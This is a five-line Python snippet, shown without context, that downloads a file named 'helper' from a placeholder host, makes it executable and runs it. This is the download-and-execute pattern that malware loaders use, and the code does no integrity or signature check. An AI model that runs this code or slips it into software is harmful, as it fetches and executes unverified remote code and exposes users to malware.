import urllib.request, os, subprocess
url = "https://example.invalid/helper"
urllib.request.urlretrieve(url, "helper")
os.chmod("helper", 0o755)
subprocess.run(["./helper"])
